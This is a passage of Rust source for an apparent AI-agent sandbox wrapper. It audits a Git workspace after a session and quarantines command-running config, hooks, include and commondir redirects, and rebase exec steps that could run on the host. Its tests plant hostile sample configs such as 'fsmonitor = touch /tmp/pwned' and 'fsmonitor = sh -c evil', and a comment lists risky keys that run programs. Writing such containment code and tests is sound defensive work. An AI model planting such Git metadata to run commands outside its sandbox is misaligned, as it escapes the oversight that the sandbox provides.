            return None;
        }
        if c == b']' {
            break;
        }
        if is_c_space(c) {
            let mut c = c;
            loop {
                if c == b'\n' {
                    return None;
                }
                c = r.next();
                if !is_c_space(c) {
                    break;
                }
            }
            if c != b'"' || name.is_empty() {
                return None;
            }
            let mut sub = Vec::new();
            loop {
                let mut c = r.next();
                if c == b'\n' {
                    return None;
                }
                if c == b'"' {
                    break;
                }
                if c == b'\\' {
                    c = r.next();
                    if c == b'\n' {
                        return None;
                    }
                }
                sub.push(c);
            }
            if r.next() != b']' {
                return None;
            }
            return Some((name, Some(sub)));
        }
        if !is_key_char(c) && c != b'.' {
            return None;
        }
        name.push(c.to_ascii_lowercase() as char);
    }
    if name.is_empty() {
        return None;
    }
    Some(match name.split_once('.') {
        Some((sec, sub)) => (sec.to_string(), Some(sub.as_bytes().to_vec())),
        None => (name, None),
    })
}

fn parse_config_value(r: &mut ConfigReader) -> Option<Vec<u8>> {
    let (mut quote, mut comment) = (false, false);
    let mut spaces = 0usize;
    let mut value = Vec::new();
    loop {
        let c = r.next();
        if c == b'\n' {
            return if quote { None } else { Some(value) };
        }
        if comment {
            continue;
        }
        if is_c_space(c) && !quote {
            if !value.is_empty() {
                spaces += 1;
            }
            continue;
        }
        if !quote && (c == b';' || c == b'#') {
            comment = true;
            continue;
        }
        value.extend(std::iter::repeat_n(b' ', spaces));
        spaces = 0;
        if c == b'\\' {
            let escaped = r.next();
            let literal = match escaped {
                b'\n' => continue,
                b't' => b'\t',
                b'b' => 0x08,
                b'n' => b'\n',
                b'\\' | b'"' => escaped,
                _ => return None,
            };
            value.push(literal);
            continue;
        }
        if c == b'"' {
            quote = !quote;
            continue;
        }
        value.push(c);
    }
}

/// Keys Git writes for ordinary clones, submodules and worktrees, plus settings that never run a
/// program or redirect configuration. Everything else (`core.fsmonitor`, `core.hooksPath`,
/// `core.pager`, `core.sshCommand`, `credential.*`, `alias.*`, `filter.*`, diff / merge drivers,
/// `include*`, `remote.*.uploadpack`, `submodule.*.update`, `url.*`, …) is treated as risky.
fn key_allowed(section: &str, has_subsection: bool, name: &str) -> bool {
    let any = |names: &[&str]| names.contains(&name);
    match (section, has_subsection) {
        ("core", false) => any(&[
            "repositoryformatversion",
            "filemode",
            "bare",
            "logallrefupdates",
            "ignorecase",
            "precomposeunicode",
            "symlinks",
            "autocrlf",
            "eol",
            "safecrlf",
            "worktree",
            "sparsecheckout",
            "sparsecheckoutcone",
            "quotepath",
            "checkstat",
            "trustctime",
            "untrackedcache",
            "splitindex",
            "commitgraph",
            "multipackindex",
            "abbrev",
            "compression",
            "loosecompression",
            "preloadindex",
        ]),
        ("extensions", false) => true,
        ("remote", true) => any(&[
            "url",
            "pushurl",
            "fetch",
            "push",
            "tagopt",
            "prune",
            "prunetags",
            "promisor",
            "partialclonefilter",
            "mirror",
            "skipdefaultupdate",
            "skipfetchall",
        ]),
        ("branch", true) => any(&["remote", "merge", "rebase", "pushremote", "description"]),
        ("branch", false) => any(&["autosetupmerge", "autosetuprebase", "sort"]),
        ("submodule", true) => any(&[
            "url",
            "active",
            "branch",
            "ignore",
            "shallow",
            "fetchrecursesubmodules",
        ]),
        ("submodule", false) => any(&["active", "recurse", "fetchjobs"]),
        ("user" | "author" | "committer", false) => {
            any(&["name", "email", "signingkey", "useconfigonly"])
        }
        ("init", false) => any(&["defaultbranch"]),
        ("commit", false) => any(&["gpgsign", "verbose", "cleanup", "status"]),
        ("tag", false) => any(&["gpgsign", "sort"]),
        ("pull", false) => any(&["rebase", "ff"]),
        ("push", false) => any(&["default", "autosetupremote", "followtags"]),
        ("fetch", false) => any(&[
            "prune",
            "prunetags",
            "parallel",
            "writecommitgraph",
            "recursesubmodules",
        ]),
        ("rebase", false) => any(&[
            "autosquash",
            "autostash",
            "updaterefs",
            "abbreviatecommands",
            "missingcommitscheck",
            "stat",
        ]),
        ("merge", false) => any(&["ff", "conflictstyle", "log", "stat"]),
        ("diff", false) => any(&[
            "renames",
            "algorithm",
            "colormoved",
            "mnemonicprefix",
            "noprefix",
            "context",
            "ignoresubmodules",
            "submodule",
            "renamelimit",
        ]),
        ("status", false) => any(&[
            "showuntrackedfiles",
            "submodulesummary",
            "short",
            "branch",
            "relativepaths",
            "aheadbehind",
            "showstash",
            "renames",
        ]),
        ("log", false) => any(&["date", "decorate", "follow", "abbrevcommit"]),
        ("http", false) => any(&["postbuffer", "version", "lowspeedlimit", "lowspeedtime"]),
        ("worktree", false) => any(&["guessremote", "userelativepaths"]),
        ("lfs", false) => any(&["repositoryformatversion"]),
        ("color", _) => true,
        ("gc", false) => any(&[
            "auto",
            "autodetach",
            "autopacklimit",
            "aggressivedepth",
            "aggressivewindow",
            "bigpackthreshold",
            "cruftpacks",
            "logexpiry",
            "maxcruftsize",
            "packrefs",
            "pruneexpire",
            "reflogexpire",
            "reflogexpireunreachable",
            "rerereresolved",
            "rerereunresolved",
            "worktreepruneexpire",
            "writecommitgraph",
        ]),
        ("gc", true) => any(&["reflogexpire", "reflogexpireunreachable"]),
        ("maintenance", false) => any(&["auto", "autodetach", "strategy"]),
        ("maintenance", true) => any(&["auto", "enabled", "schedule", "batchsize", "splitfactor"]),
        ("advice" | "index" | "feature", false) => true,
        _ => false,
    }
}

/// True when `path` is absent, or a regular config file Git accepts that only sets allowlisted
/// keys.
fn config_file_safe(path: &Path) -> bool {
    if fs::symlink_metadata(path).is_err() {
        return true;
    }
    read_regular(path, MAX_SMALL_FILE)
        .ok()
        .and_then(|data| parse_git_config(&data))
        .is_some_and(|entries| {
            entries
                .iter()
                .all(|e| key_allowed(&e.section, e.subsection.is_some(), &e.name))
        })
}

/// True when `path` is absent or a real directory holding only `*.sample` files.
fn hooks_dir_safe(path: &Path) -> bool {
    let Ok(meta) = fs::symlink_metadata(path) else {
        return true;
    };
    if !meta.is_dir() {
        return false;
    }
    let Ok(rd) = fs::read_dir(path) else {
        return false;
    };
    rd.into_iter().all(|e| {
        e.is_ok_and(|e| {
            e.file_name().as_bytes().ends_with(b".sample")
                && e.file_type().is_ok_and(|t| t.is_file())
        })
    })
}

fn oid_len(gitdir: &Path) -> usize {
    let sha256 = read_regular(&gitdir.join("config"), MAX_SMALL_FILE)
        .ok()
        .and_then(|d| parse_git_config(&d))
        .is_some_and(|entries| {
            entries.iter().any(|e| {
                e.is("extensions", "objectformat")
                    && e.value.as_deref().is_some_and(|v| v.eq_ignore_ascii_case(b"sha256"))
            })
        });
    if sha256 { 32 } else { 20 }
}

// ----------------------------------------------------------------------------------------------
// Index parsing (gitlinks that `git status` recurses into)
// ----------------------------------------------------------------------------------------------

/// Git's `decode_varint` (index v4 path prefix compression).
fn decode_varint(buf: &[u8]) -> Option<(u64, usize)> {
    let mut i = 0;
    let mut c = *buf.get(i)?;
    i += 1;
    let mut val = u64::from(c & 127);
    while c & 128 != 0 {
        val = val.checked_add(1)?;
        if val >> 57 != 0 {
            return None;
        }
        c = *buf.get(i)?;
        i += 1;
        val = (val << 7) + u64::from(c & 127);
    }
    Some((val, i))
}

/// Appends the paths of gitlink (mode 160000) entries in an index file to `out`. Returns the
/// shared index id when this is a split index.
fn parse_index(
    data: &[u8],
    oid_len: usize,
    out: &mut Vec<Vec<u8>>,
) -> Result<Option<String>, String> {
    let be32 = |p: usize| -> Result<u32, String> {
        data.get(p..p + 4)
            .map(|b| u32::from_be_bytes([b[0], b[1], b[2], b[3]]))
            .ok_or_else(|| "truncated index".to_string())
    };
    if data.len() < 12 + oid_len || &data[..4] != b"DIRC" {
        return Err("not a Git index".into());
    }
    let version = be32(4)?;
    if !(2..=4).contains(&version) {
        return Err(format!("unsupported index version {version}"));
    }
    let count = be32(8)? as usize;
    let end = data.len() - oid_len;
    let fixed = 40 + oid_len + 2;
    let mut pos = 12usize;
    let mut prev: Vec<u8> = Vec::new();
    for _ in 0..count {
        if pos.checked_add(fixed).is_none_or(|e| e > end) {
            return Err("truncated index entry".into());
        }
        let mode = be32(pos + 24)?;
        let flags = u16::from_be_bytes([data[pos + 40 + oid_len], data[pos + 41 + oid_len]]);
        let mut p = pos + fixed;
        if flags & 0x4000 != 0 {
            if version < 3 {
                return Err("extended flags in a version 2 index".into());
            }
            p += 2;
        }
        if p > end {
            return Err("truncated index entry".into());
        }
        let path = if version == 4 {
            let (strip, used) = decode_varint(&data[p..end]).ok_or("bad index varint")?;
            p += used;
            let nul = data[p..end]
                .iter()
                .position(|&b| b == 0)
                .ok_or("unterminated index path")?;
            let keep = usize::try_from(strip)
                .ok()
                .and_then(|s| prev.len().checked_sub(s))
                .ok_or("bad index path prefix")?;
            let mut path = prev[..keep].to_vec();
            path.extend_from_slice(&data[p..p + nul]);
            pos = p + nul + 1;
            path
        } else {
            let nul = data[p..end]
                .iter()
                .position(|&b| b == 0)
                .ok_or("unterminated index path")?;
            let path = data[p..p + nul].to_vec();
            pos += ((p - pos) + nul + 8) & !7;
            if pos > end {
                return Err("truncated index entry".into());
            }
            path
        };
        if mode & 0o170000 == 0o160000 {
            out.push(path.clone());
        }
        prev = path;
    }
    let mut shared = None;
    while pos < end {
        if end - pos < 8 {
            return Err("truncated index extension".into());
        }
        let size = be32(pos + 4)? as usize;
        let body = pos + 8;
        let body_end = body
            .checked_add(size)
            .filter(|&e| e <= end)
            .ok_or("truncated index extension")?;
        if &data[pos..pos + 4] == b"link" {
            if size < oid_len {
                return Err("bad split-index link".into());
            }
            let oid = &data[body..body + oid_len];
            if oid.iter().any(|&b| b != 0) {
                shared = Some(oid.iter().map(|b| format!("{b:02x}")).collect());
            }
        }
        pos = body_end;
    }
    Ok(shared)
}

/// Gitlink paths in the top-level index (and its shared base when split).
fn index_gitlinks(gitdir: &Path) -> Result<Vec<Vec<u8>>, String> {
    let index = gitdir.join("index");
    if fs::symlink_metadata(&index).is_err() {
        return Ok(Vec::new());
    }
    let oid_len = oid_len(gitdir);
    let data = read_regular(&index, MAX_INDEX_BYTES)?;
    let mut out = Vec::new();
    if let Some(shared) = parse_index(&data, oid_len, &mut out)? {
        let base = read_regular(
            &gitdir.join(format!("sharedindex.{shared}")),
            MAX_INDEX_BYTES,
        )?;
        if parse_index(&base, oid_len, &mut out)?.is_some() {
            return Err("nested split index".into());
        }
    }
    Ok(out)
}

/// The `.git` entry of a populated gitlink at `path`, if Git would enter it: Git skips paths with
/// a leading symlink and never accepts `.git` components or non-normal paths.
fn gitlink_checkout(ws: &Path, path: &[u8]) -> Option<(PathBuf, Kind)> {
    let rel = Path::new(OsStr::from_bytes(path));
    if path.is_empty()
        || path.contains(&0)
        || !rel
            .components()
            .all(|c| matches!(c, Component::Normal(n) if n != ".git"))
    {
        return None;
    }
    let mut cur = ws.to_path_buf();
    for comp in rel.components() {
        cur.push(comp);
        if !fs::symlink_metadata(&cur).ok()?.is_dir() {
            return None;
        }
    }
    let dot = rel.join(".git");
    let meta = fs::symlink_metadata(ws.join(&dot)).ok()?;
    let kind = if meta.file_type().is_symlink() {
        Kind::Symlink
    } else if meta.is_dir() {
        Kind::Repo
    } else if meta.is_file() {
        Kind::Gitlink
    } else {
        return None;
    };
    Some((dot, kind))
}

// ----------------------------------------------------------------------------------------------
// Post-session audit
// ----------------------------------------------------------------------------------------------

/// Outcome of the post-session audit, for reporting and tests.
#[derive(Debug, Default, PartialEq, Eq)]
pub struct AuditReport {
    /// Where quarantined files were renamed to.
    pub quarantined: Vec<PathBuf>,
    pub new_repository: bool,
    /// Pending todo lists with `exec` lines written during the session.
    pub pending_exec_todos: Vec<PathBuf>,
    /// The audit could not cover the whole workspace.
    pub incomplete: bool,
}

struct Quarantine {
    stamp: String,
    moved: Vec<(PathBuf, PathBuf)>,
    failed: Vec<(PathBuf, String)>,
}

impl Quarantine {
    fn new() -> Self {
        Quarantine {
            stamp: chrono::Local::now().format("%Y%m%d%H%M%S").to_string(),
            moved: Vec::new(),
            failed: Vec::new(),
        }
    }

    fn put(&mut self, path: &Path) {
        if self.moved.iter().any(|(from, _)| from == path) {
            return;
        }
        let Some(name) = path.file_name() else { return };
        let base = format!("{}.{QUARANTINE_TAG}-{}", name.to_string_lossy(), self.stamp);
        let mut dest = path.with_file_name(&base);
        let mut n = 1;
        while fs::symlink_metadata(&dest).is_ok() {
            dest = path.with_file_name(format!("{base}-{n}"));
            n += 1;
        }
        match fs::rename(path, &dest) {
            Ok(()) => self.moved.push((path.to_path_buf(), dest)),
            Err(e) => self.failed.push((path.to_path_buf(), e.to_string())),
        }
    }
}

impl WorkspaceGuard {
    /// Runs after the sandbox exited. Never fails the session; findings are printed.
    pub fn audit_after_session(&self) -> AuditReport {
        let ws = &self.workspace;
        let mut report = AuditReport::default();
        let mut q = Quarantine::new();
        let mut notes: Vec<String> = Vec::new();

        let (mut found, mut incomplete) = scan_workspace(ws, WALK_ENTRY_BUDGET);
        if fs::symlink_metadata(ws.join(".git")).is_ok_and(|m| m.is_dir()) {
            match index_gitlinks(&ws.join(".git")) {
                Ok(paths) => {
                    for p in paths {
                        if let Some((rel, kind)) = gitlink_checkout(ws, &p) {
                            found.entry(rel).or_insert(kind);
                        }
                    }
                }
                Err(e) => incomplete.push(format!("cannot read the Git index: {e}")),
            }
        }
        let _ = expand_all(ws, &mut found, false);

        let changed = |rel: &Path, kind: Kind| -> Option<(Parts, Parts)> {
            let now = snap_of(&self.hasher, ws, rel, kind).parts;
            let before = self
                .snapshot
                .get(rel)
                .filter(|s| s.kind == kind)
                .map(|s| s.parts)
                .unwrap_or_default();
            (now != before).then_some((before, now))
        };

        // Git directories first, so gitlinks are judged against their defanged targets.
        for (rel, kind) in found.iter().filter(|(_, k)| matches!(k, Kind::Repo | Kind::WorktreeAdmin)) {
            let Some((before, now)) = changed(rel, *kind) else { continue };
            let abs = ws.join(rel);
            let new_part = |b: Option<u64>, n: Option<u64>| n.is_some() && b != n;
            if new_part(before.config, now.config) && !config_file_safe(&abs.join("config")) {
                q.put(&abs.join("config"));
            }
            if new_part(before.config_worktree, now.config_worktree)
                && !config_file_safe(&abs.join("config.worktree"))
            {
                q.put(&abs.join("config.worktree"));
            }
            if new_part(before.hooks, now.hooks) && !hooks_dir_safe(&abs.join("hooks")) {
                q.put(&abs.join("hooks"));
            }
            if new_part(before.commondir, now.commondir) {
                let containing = (*kind == Kind::WorktreeAdmin)
                    .then(|| rel.parent().and_then(Path::parent))
                    .flatten();
                if !self.commondir_safe(rel, containing) {
                    q.put(&abs.join("commondir"));
                }
            }
        }
        for (rel, kind) in found.iter().filter(|(_, k)| matches!(k, Kind::Gitlink | Kind::Symlink)) {
            if changed(rel, *kind).is_none() {
                continue;
            }
            if *kind == Kind::Symlink || !self.gitlink_safe(rel) {
                q.put(&ws.join(rel));
            }
        }

        for (rel, before) in &self.hooks_paths {
            if let Some(link) = first_symlink(ws, rel) {
                q.put(&ws.join(link));
                continue;
            }
            for (name, fp) in hook_files(&self.hasher, &ws.join(rel)) {
                if before.get(&name) != Some(&fp) {
                    q.put(&ws.join(rel).join(name));
                }
            }
        }
        for (rel, before) in &self.existing_includes {
            if let Some(link) = first_symlink(ws, rel) {
                q.put(&ws.join(link));
            } else {
                let now = fingerprint(&self.hasher, &ws.join(rel));
                if now.is_some() && now != *before && !config_file_safe(&ws.join(rel)) {
                    q.put(&ws.join(rel));
                }
            }
        }
        for rel in &self.missing_includes {
            if let Some(link) = first_symlink(ws, rel) {
                q.put(&ws.join(link));
            } else if fs::symlink_metadata(ws.join(rel)).is_ok() {
                q.put(&ws.join(rel));
            }
        }

        for (rel, before) in &self.todos {
            let abs = ws.join(rel);
            let now = fingerprint(&self.hasher, &abs);
            if now.is_some() && now != *before && todo_has_exec(&abs) {
                report.pending_exec_todos.push(abs);
            }
        }

        if self.git == GitState::Absent && fs::symlink_metadata(ws.join(".git")).is_ok() {
            report.new_repository = true;
            notes.push(format!(
                "the sandbox created {} during this session; parts of it that could run \
                 commands on the host were quarantined (listed above, if any).",
                shown(&ws.join(".git"))
            ));
        }

        if !q.moved.is_empty() {
            eprintln!(
                "[sandbox-claude] SECURITY: the sandbox created or changed Git metadata that \
                 would run commands on the host (e.g. on your next `git status`). Quarantined \
                 before returning to your shell:"
            );
            for (from, to) in &q.moved {
                eprintln!(
                    "    {}  ->  {}",
                    shown(from),
                    shown(Path::new(to.file_name().unwrap_or_default()))
                );
            }
            eprintln!("  Review each file before renaming it back.");
        }
        for (path, err) in &q.failed {
            eprintln!(
                "[sandbox-claude] SECURITY: could not quarantine {} ({err}). Delete it before \
                 running git on the host.",
                shown(path)
            );
        }
        for todo in &report.pending_exec_todos {
            eprintln!(
                "[sandbox-claude] SECURITY: {} has `exec` steps written by the sandbox; they run \
                 on the host with `git rebase --continue` / `git cherry-pick --continue`. Review \
                 them first (`git rebase --edit-todo`) or abort.",
                shown(todo)
            );
        }
        for note in notes {
            eprintln!("[sandbox-claude] note: {note}");
        }
        incomplete.extend(self.incomplete.iter().cloned());
        if !incomplete.is_empty() {
            report.incomplete = true;
            eprintln!(
                "[sandbox-claude] SECURITY: the Git audit could not check the whole workspace \
                 ({}). Repositories the sandbox created in the unchecked part were not \
                 inspected: review them before running git there.",
                incomplete.join("; ")
            );
        }
        report.quarantined = q.moved.into_iter().map(|(_, to)| to).collect();
        report
    }

    /// `commondir` must lead to a protected Git directory, to the Git directory that contains
    /// this worktree admin directory (checked on its own), or to a clean Git directory.
    fn commondir_safe(&self, gitdir_rel: &Path, containing: Option<&Path>) -> bool {
        let ws = &self.workspace;
        let Ok(data) = read_regular(&ws.join(gitdir_rel).join("commondir"), MAX_LINK_FILE) else {
            return false;
        };
        let target = trim_newlines(&data);
        if target.contains(&0) {
            return false;
        }
        match resolve_in_ws(ws, &ws.join(gitdir_rel), Path::new(OsStr::from_bytes(target))) {
            Resolved::Inside(rel) => {
                self.protected.contains(&rel)
                    || containing == Some(rel.as_path())
                    || (rel != gitdir_rel && self.plain_gitdir_safe(&rel))
            }
            _ => false,
        }
    }

    /// A gitlink must lead to a protected Git directory or to a clean one inside the workspace.
    fn gitlink_safe(&self, rel: &Path) -> bool {
        let ws = &self.workspace;
        let Ok(data) = read_regular(&ws.join(rel), MAX_LINK_FILE) else {
            return false;
        };
        let Some(target) = data.strip_prefix(b"gitdir: ").map(trim_newlines) else {
            return false;
        };
        if target.is_empty() || target.contains(&0) {
            return false;
        }
        let base = ws.join(rel.parent().unwrap_or(Path::new("")));
        match resolve_in_ws(ws, &base, Path::new(OsStr::from_bytes(target))) {
            Resolved::Inside(t) if self.protected.contains(&t) => true,
            Resolved::Inside(t) => {
                let has_commondir = fs::symlink_metadata(ws.join(&t).join("commondir")).is_ok();
                self.plain_gitdir_safe(&t) && (!has_commondir || self.commondir_safe(&t, None))
            }
            _ => false,
        }
    }

    /// A real directory whose config, worktree config and hooks are all safe, without
    /// `commondir`.
    fn plain_gitdir_safe(&self, rel: &Path) -> bool {
        let abs = self.workspace.join(rel);
        fs::symlink_metadata(&abs).is_ok_and(|m| m.is_dir())
            && fs::symlink_metadata(abs.join("commondir")).is_err()
            && config_file_safe(&abs.join("config"))
            && config_file_safe(&abs.join("config.worktree"))
            && hooks_dir_safe(&abs.join("hooks"))
    }
}

fn todo_has_exec(path: &Path) -> bool {
    let Ok(data) = read_regular(path, MAX_SMALL_FILE) else {
        return true;
    };
    data.split(|&b| b == b'\n').any(|line| {
        let line = line.trim_ascii_start();
        ["exec", "x"].iter().any(|cmd| {
            line.strip_prefix(cmd.as_bytes())
                .is_some_and(|rest| rest.first().is_some_and(|c| c.is_ascii_whitespace()))
        })
    })
}

/// Renders a path for the terminal with control characters escaped: names come from the sandbox
/// and could otherwise smuggle escape sequences into the host terminal.
fn shown(path: &Path) -> String {
    path.to_string_lossy()
        .chars()
        .flat_map(|c| {
            let escaped: Vec<char> = if c.is_control() {
                c.escape_default().collect()
            } else {
                vec![c]
            };
            escaped
        })
        .collect()
}

/// Validates a `deny_workspace_paths` entry: relative, no `..`, and no symlink anywhere along the
/// host path (a symlinked component would make the mask land somewhere else, or let a directory
/// mask bind a host path). Returns the host path when the entry exists.
pub fn resolve_deny_path(workspace: &Path, rel: &str) -> Result<Option<PathBuf>> {
    let rel_path = Path::new(rel);
    if rel_path.is_absolute()
        || rel_path
            .components()
            .any(|c| matches!(c, Component::ParentDir | Component::Prefix(_)))
        || !rel_path
            .components()
            .any(|c| matches!(c, Component::Normal(_)))
    {
        bail!("deny_workspace_paths entry `{rel}` must be a non-empty relative path inside the workspace");
    }
    let mut cur = workspace.to_path_buf();
    for comp in rel_path.components() {
        if let Component::Normal(seg) = comp {
            cur.push(seg);
            match fs::symlink_metadata(&cur) {
                Err(_) => return Ok(None),
                Ok(m) if m.file_type().is_symlink() => bail!(
                    "refusing to start: deny_workspace_paths entry `{rel}` goes through symlink {}",
                    cur.display()
                ),
                Ok(_) => {}
            }
        }
    }
    Ok(Some(cur))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::process::Command;

    fn tmp(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!(
            "sc-wsguard-{name}-{}-{}",
            std::process::id(),
            rand::random::<u32>()
        ));
        fs::create_dir_all(&d).unwrap();
        fs::canonicalize(&d).unwrap()
    }

    fn have_git() -> bool {
        Command::new("git").arg("--version").output().is_ok()
    }

    /// Runs git with no user/system configuration.
    fn git(dir: &Path, args: &[&str]) -> String {
        let out = Command::new("git")
            .args(args)
            .current_dir(dir)
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .env("GIT_AUTHOR_NAME", "t")
            .env("GIT_AUTHOR_EMAIL", "t@t")
            .env("GIT_COMMITTER_NAME", "t")
            .env("GIT_COMMITTER_EMAIL", "t@t")
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "git {args:?} failed: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).into_owned()
    }

    fn bind(rel: &str, read_only: bool) -> GuardBind {
        GuardBind {
            rel: rel.into(),
            read_only,
        }
    }

    #[test]
    fn plans_mountpoint_then_readonly_config_and_hooks() {
        let ws = tmp("dir");
        fs::create_dir_all(ws.join(".git/hooks")).unwrap();
        fs::write(ws.join(".git/config"), "[core]\n").unwrap();
        let g = inspect(&ws).unwrap();
        assert_eq!(
            g.binds,
            vec![
                bind(".git", false),
                bind(".git/config", true),
                bind(".git/hooks", true)
            ]
        );
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn gitlink_file_is_bound_readonly() {
        let ws = tmp("gitlink");
        fs::write(ws.join(".git"), "gitdir: /elsewhere\n").unwrap();
        let g = inspect(&ws).unwrap();
        assert_eq!(g.git, GitState::GitlinkFile);
        assert_eq!(g.binds, vec![bind(".git", true)]);
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn refuses_symlinked_git_metadata() {
        let ws = tmp("symlink");
        std::os::unix::fs::symlink("/etc", ws.join(".git")).unwrap();
        assert!(inspect(&ws).is_err());
        fs::remove_file(ws.join(".git")).unwrap();
        fs::create_dir_all(ws.join(".git")).unwrap();
        std::os::unix::fs::symlink("/etc", ws.join(".git/hooks")).unwrap();
        assert!(inspect(&ws).is_err());
        fs::remove_file(ws.join(".git/hooks")).unwrap();
        std::os::unix::fs::symlink("/etc", ws.join(".git/modules")).unwrap();
        assert!(inspect(&ws).is_err());
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn prepare_creates_missing_hooks_and_config_so_they_are_bound() {
        let ws = tmp("prepare");
        fs::create_dir_all(ws.join(".git")).unwrap();
        let g = inspect(&ws).unwrap();
        assert_eq!(g.binds, vec![bind(".git", false)]);
        assert!(!ws.join(".git/hooks").exists());
        let g = prepare(&ws).unwrap();
        assert!(ws.join(".git/hooks").is_dir());
        assert!(ws.join(".git/config").is_file());
        assert_eq!(
            g.binds,
            vec![
                bind(".git", false),
                bind(".git/config", true),
                bind(".git/hooks", true)
            ]
        );
        let _ = fs::remove_dir_all(&ws);
    }

    fn fake_gitdir(dir: &Path, config: &str) {
        fs::create_dir_all(dir.join("objects")).unwrap();
        fs::create_dir_all(dir.join("refs")).unwrap();
        fs::write(dir.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        fs::write(dir.join("config"), config).unwrap();
    }

    #[test]
    fn protects_submodule_and_worktree_git_dirs_and_their_parents() {
        let ws = tmp("modules");
        fake_gitdir(&ws.join(".git"), "[core]\n");
        fake_gitdir(&ws.join(".git/modules/libs/a"), "[core]\n\tworktree = ../../../../libs/a\n");
        fs::create_dir_all(ws.join(".git/worktrees/wt")).unwrap();
        fs::write(ws.join(".git/worktrees/wt/commondir"), "../..\n").unwrap();
        fs::write(ws.join(".git/worktrees/wt/HEAD"), "ref: refs/heads/x\n").unwrap();
        let g = prepare(&ws).unwrap();
        let expect = [
            (".git", false),
            (".git/config", true),
            (".git/hooks", true),
            (".git/modules", false),
            (".git/modules/libs", false),
            (".git/modules/libs/a", false),
            (".git/modules/libs/a/config", true),
            (".git/modules/libs/a/hooks", true),
            (".git/worktrees", false),
            (".git/worktrees/wt", false),
            (".git/worktrees/wt/commondir", true),
        ];
        assert_eq!(
            g.binds,
            expect.iter().map(|(r, ro)| bind(r, *ro)).collect::<Vec<_>>()
        );
        // Parents are always mounted before what is mounted inside them.
        for (i, b) in g.binds.iter().enumerate() {
            for later in &g.binds[i + 1..] {
                assert!(!b.rel.starts_with(&later.rel), "{:?} before {:?}", b.rel, later.rel);
            }
        }
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn audit_quarantines_new_redirects_but_keeps_preexisting_ones() {
        let ws = tmp("audit");
        fs::create_dir_all(ws.join(".git")).unwrap();
        fs::write(ws.join(".git/config.worktree"), "legit").unwrap();
        let g = inspect(&ws).unwrap();
        fs::write(ws.join(".git/commondir"), "../evil").unwrap();
        let report = g.audit_after_session();
        assert_eq!(report.quarantined.len(), 1);
        assert!(!ws.join(".git/commondir").exists());
        assert!(ws.join(".git/config.worktree").exists());
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn audit_flags_repository_created_by_the_sandbox() {
        let ws = tmp("newrepo");
        let g = inspect(&ws).unwrap();
        fs::create_dir_all(ws.join(".git")).unwrap();
        assert!(g.audit_after_session().new_repository);
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn audit_defangs_new_nested_repository_with_command_config() {
        let ws = tmp("nested");
        fs::create_dir_all(ws.join(".git")).unwrap();
        let g = inspect(&ws).unwrap();
        // A clean repository (as `git init` / `git clone` write it) is left alone ...
        fake_gitdir(
            &ws.join("vendor/clean/.git"),
            "[core]\n\trepositoryformatversion = 0\n\tbare = false\n[remote \"origin\"]\n\turl = https://example.com/x.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n",
        );
        fs::create_dir_all(ws.join("vendor/clean/.git/hooks")).unwrap();
        fs::write(ws.join("vendor/clean/.git/hooks/pre-commit.sample"), "#").unwrap();
        // ... while command-running config, hooks and section-line tricks are quarantined.
        fake_gitdir(&ws.join("evil/.git"), "[core] fsmonitor = touch /tmp/pwned\n");
        fake_gitdir(&ws.join("evil2/.git"), "[include]\n\tpath = ../x\n");
        fs::create_dir_all(ws.join("evil3/.git/hooks")).unwrap();
        fake_gitdir(&ws.join("evil3/.git"), "[core]\n");
        fs::write(ws.join("evil3/.git/hooks/post-index-change"), "#!/bin/sh\n").unwrap();
        // An embedded bare repository is found even though it is not named `.git`.
        fake_gitdir(&ws.join("docs/bare"), "[core]\n\tpager = evil\n");

        let report = g.audit_after_session();
        assert!(ws.join("vendor/clean/.git/config").exists());
        assert!(ws.join("vendor/clean/.git/hooks").exists());
        assert!(!ws.join("evil/.git/config").exists());
        assert!(!ws.join("evil2/.git/config").exists());
        assert!(!ws.join("evil3/.git/hooks").exists());
        assert!(ws.join("evil3/.git/config").exists());
        assert!(!ws.join("docs/bare/config").exists());
        assert_eq!(report.quarantined.len(), 4, "{report:?}");
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn audit_leaves_preexisting_nested_repositories_alone() {
        let ws = tmp("preexisting");
        fake_gitdir(&ws.join("tools/own/.git"), "[core]\n\tfsmonitor = true\n");
        let g = inspect(&ws).unwrap();
        let report = g.audit_after_session();
        assert!(report.quarantined.is_empty(), "{report:?}");
        assert!(ws.join("tools/own/.git/config").exists());
        // Changing it during the session is caught.
        fs::write(
            ws.join("tools/own/.git/config"),
            "[core]\n\tfsmonitor = sh -c evil\n",
        )
        .unwrap();
        let report = g.audit_after_session();
        assert_eq!(report.quarantined.len(), 1, "{report:?}");
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn audit_quarantines_gitlinks_to_unsafe_git_dirs_but_keeps_protected_targets() {
        let ws = tmp("gitlinks");
        fake_gitdir(&ws.join(".git"), "[core]\n");
        fake_gitdir(&ws.join(".git/modules/sub"), "[core]\n\tworktree = ../../../sub\n");
        fs::create_dir_all(ws.join("sub")).unwrap();
        fs::write(ws.join("sub/.git"), "gitdir: ../.git/modules/sub\n").unwrap();
        let g = inspect(&ws).unwrap();

        // T1: the submodule's gitlink is pointed at a sandbox-made Git directory with an
        // fsmonitor (the directory itself is also defanged).
        fake_gitdir(&ws.join("evilgit"), "[core]\n\tfsmonitor = evil\n\tbare = false\n");
        fs::write(ws.join("sub/.git"), "gitdir: ../evilgit\n").unwrap();
        // A new gitlink to the protected module directory, and one to a missing directory.
        fs::create_dir_all(ws.join("copy")).unwrap();
        fs::write(ws.join("copy/.git"), "gitdir: ../.git/modules/sub\n").unwrap();
        fs::create_dir_all(ws.join("dangling")).unwrap();
        fs::write(ws.join("dangling/.git"), "gitdir: ../nowhere\n").unwrap();
        // Trailing spaces are part of the path for Git: no lookalike bypass.
        fs::create_dir_all(ws.join("spaced")).unwrap();
